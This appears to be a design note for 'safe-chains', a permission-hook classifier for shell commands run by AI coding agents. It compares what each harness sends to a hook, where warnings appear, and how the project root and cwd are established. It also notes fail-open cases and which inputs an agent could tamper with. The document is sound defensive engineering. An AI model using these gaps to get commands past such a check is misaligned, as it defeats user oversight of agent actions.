| opencode | No context-only field on `permission.evaluate` (`event.message` is ignored on `ask` in the v2.3.0 TUI, replaced in `opencode run`, and surfaced only on `deny`) | default abstain |

Targets without verified support keep `HookFormat::render_context`'s default,
which emits an empty body — i.e. exactly the prior abstain behavior, no
regression. Promote a target out of the default only after confirming its hook
schema has a context field that does not change the permission outcome.

Source of the verified Claude facts: Claude Code hooks documentation
(`hookSpecificOutput.additionalContext`, `permissionDecision` values, and that
`ask`/`deny` override the user's allowlist while `additionalContext` alone does
not).

## User-visible warnings (project config)

When a skipped project `.safe-chains.toml` (unpinned, edited, symlink-outside,
unreadable, > 1 MiB, or rejected) sits at or below the workspace root walk,
`HookFormat::attach_warning` adds a one-line warning without altering `exit_code`
or any decision pointer.

Droid's hooks reference says `systemMessage` is "Shown to the user as a hook warning, and never
sent to the model" (https://docs.factory.com/reference/hooks-reference, read 2026-12-24). Qwen
Code's hooks page lists `systemMessage` without saying who sees it. In the published 0.31.0
package (read, not driven live), `firePreToolUseHook` does not return it,
`processCommonHookOutputFields` writes it to the debug log, and the one `hook-progress` listener
(ACP) forwards the hook's lifecycle without it.

| Target | Event | Where shown | Cannot show on |
|---|---|---|---|
| Claude | `PreToolUse` | top-level `systemMessage` (`allow` & `Defer`) | silent blank-command abstain |
| Qwen | `PreToolUse` | not on screen: `systemMessage` is sent, and 0.31.0 writes it to its debug log | all calls |
| Droid | `PreToolUse` | top-level `systemMessage` (`allow` & `Defer`) | silent blank-command abstain |
| Cursor | `beforeShellExecution` | top-level `user_message` (`allow` & `deny`) | `Defer` (empty stdout; no safe non-decision JSON documented) |
| Gemini | `BeforeTool` | top-level `systemMessage` (`allow`) | `Defer` (non-empty JSON without `decision` fails open as `allow`) |
| agy | `PreToolUse` | prepended to `reason` (`force_ask` / `ask` / `deny`) | `auto_approve` (`allow`; no user prompt or `systemMessage`) |
| Grok | `PreToolUse` | prepended to `reason` + `permissionDecisionReason` (`ask` & `deny`) | `allow` (no user prompt or `systemMessage`) |
| Codex | `PreToolUse` | prepended to `permissionDecisionReason` (`deny`) | `allow` (empty stdout required; extra fields unsupported) |
| Codex | `PermissionRequest` | none | all decisions (`allow` accepts only `decision.behavior`; `Defer` must stay empty) |
| Copilot | `preToolUse` | none | all decisions (v1.0.101 has no `systemMessage`; `Defer` must stay empty) |
| opencode | no hook installed | none | all calls (`hook_format()` is `None`) |

## Hook payload capabilities — what each harness can pass

We currently parse only `command` (+ `cwd`, into `HookInput.cwd`, unused so far).
But the harnesses hand a hook far more, and the **project root** in particular is
what an accurate cwd-aware classifier needs (HP-19): resolving `cwd + relative`
only tells "in the project" from "in /etc" if we know the root, and safe-chains
must never touch the filesystem to find it, so it has to arrive as input.

**Working-directory / project-root availability** (⚠️ reverse-engineered from
harness docs + our own parsers; not yet verified against live harnesses — see the
e2e note):

| Harness  | `cwd` (payload) | project root | root arrives via |
|----------|:---------------:|:------------:|------------------|
| Claude   | ✅ (live-verified v2.1.346, canonicalized) | ✅ (live-verified v2.1.346) | `CLAUDE_PROJECT_DIR` env var (hook process, canonicalized) |
| Cursor   | ✅ | ✅ | `workspace_roots[]` in the payload JSON |
| Gemini   | ✅ (also `GEMINI_CWD` env; `tool_input.dir_path` is read as the cwd when present) | ✅ | `GEMINI_PROJECT_DIR` env var |
| agy      | ✅ (top-level `cwd`; absolute `toolCall.args.Cwd` overrides it; neither means unknown) | ✅ | `workspacePaths[0]` in the payload |
| Grok     | ✅ (event `cwd` is the session directory on grok's own shell; an absolute `toolInput.cwd` that differs is where the command runs) | ✅ | `workspaceRoot` in the payload (also `GROK_WORKSPACE_ROOT` and `CLAUDE_PROJECT_DIR`) |
| Droid    | ✅ (live-verified v1.39.0) | ✅ (live-verified v1.39.0; equals `--cwd`) | `FACTORY_PROJECT_DIR` env var |
| Qwen     | ✅ (`tool_input.directory` live-verified v0.31.0) | ✅ (live-verified v0.31.0) | `QWEN_PROJECT_DIR` env var |
| Codex    | ✅ (the command's own folder from 0.166, model-chosen; before, the turn's). `PreToolUse` `tool_target_is_remote: true` (0.175+) leaves the host folder in `cwd`; the command's folder stays unknown and host files are never inspected | ❌ | no distinct project root; the hook process's own folder (the turn's) is the root. `workspace_roots`, `workspace_cwd`, `parent_tool_use_id`, and `review_only` are not read |
| Copilot  | ✅ (live-verified v1.0.129) | ✅ (live-verified v1.0.129; equals `cwd` in temp repo subdirs) | `COPILOT_PROJECT_DIR` env var |
| opencode | ✅ (live-verified v2.3.0: `input.workdir` resolved against `session.location.directory`) | ✅ (live-verified v2.3.0: envelope `root` from `ctx.location.directory`) | plugin sends startup `ctx.location.directory` as envelope `root` (no `--root`, so `is_workspace_root` applies), `cwd` from verified `session.location.directory`, and optional resolved `workdir` separately |

So **9 of 10 give a distinct project root** (env var for 5, payload for cursor,
agy, Grok, and the opencode plugin); Codex gives `cwd` without a separate root. When a hook reports a cwd but no root, that reported cwd becomes the root when it
lies inside a known workspace. A directory the model names in place of that cwd
(`Cwd`, `dir_path`, `directory`, `toolInput.cwd`) — and a model-written or unknown-origin
top-level `cwd` when a project root is named (`Antigravity`, `Cursor`, `Grok`, `Droid`, `Codex`, `Copilot`) —
is where the command runs and drops the project root to unknown when it leaves the root or cannot
be placed. When the hook reports neither, or a cwd that is not a known workspace, the
command is judged in an unknown folder: reads still approve, and anything that
writes or runs the folder's code prompts.
Env-var roots are read from the hook *process* env (set by the harness, not the
agent's shell), so they are reasonably tamper-resistant.

**The full rubric — everything a harness may pass** (union; no harness sends all).
Kept as a menu for *future* safe-chains features, with the plausible use:

| Field (varies in name/casing) | Harnesses | Possible safe-chains use |
|---|---|---|
| `command` / `tool_input.command` | all | the thing we classify (why we exist) |
| `tool_name` | Claude, Gemini, Codex, Droid, Copilot, Qwen, opencode | scope the hook to the shell tool; skip non-shell tools |
| `cwd` | all | cwd-aware classification (HP-19 #1) |
| project root (env / `workspace_roots`) | Claude, Cursor, Gemini, Droid, Qwen, Copilot, agy, Grok, opencode | the root HP-19 needs |
| `session_id` / `conversation_id` | all | **unforgeable session key for HP-17** session grants |
| `transcript_path` | Claude, Gemini, Codex, Droid, Qwen | richer context; audit trail |
| `hook_event_name` | most | confirm we're on the pre-exec event |
| `tool_use_id` / `turn_id` / `generation_id` | Claude, Codex, Cursor, Copilot (`toolCallId`), Qwen | correlate a decision to a specific call |
| `model` | Claude (since v2.1.345), Codex, Cursor | per-model policy |
| `permission_mode` | Claude (`default`, `acceptEdits`, `plan`, `auto`, `dontAsk`, `bypassPermissions`), Droid, Qwen (`default`, `plan`, `auto_edit`, `auto`, `yolo`), Codex (`default`, `acceptEdits`, `plan`, `dontAsk`, `bypassPermissions`) | respect the user's current mode |
| `scratchpad_dir` | Claude (since v2.1.257; optional, absent in `-p` without a scratchpad) | session scratchpad recognition without path guessing |
| `timestamp` | Gemini, Qwen, Copilot | logging |
| `cursor_version` / cli version | Cursor | version-gate quirks |
| `user_email` | Cursor | attribution |
| `last_assistant_message` / `input_messages` | Codex (legacy notify) | intent context |

**e2e testing.** Claude (`CLAUDE_PROJECT_DIR`, v2.1.346), `agy` (`workspacePaths[0]`, v1.6.0),
Qwen (`QWEN_PROJECT_DIR`, v0.31.0), Copilot (`COPILOT_PROJECT_DIR`, v1.0.129), and Droid
(`FACTORY_PROJECT_DIR`, v1.39.0) are now verified live in hook process environments; the remaining
unmarked ✅ cells (`GEMINI_PROJECT_DIR`, Cursor `workspace_roots[]`, Grok `workspaceRoot`) are still
from docs/parsers, so keep None-fallbacks so an absent field is never a security regression.
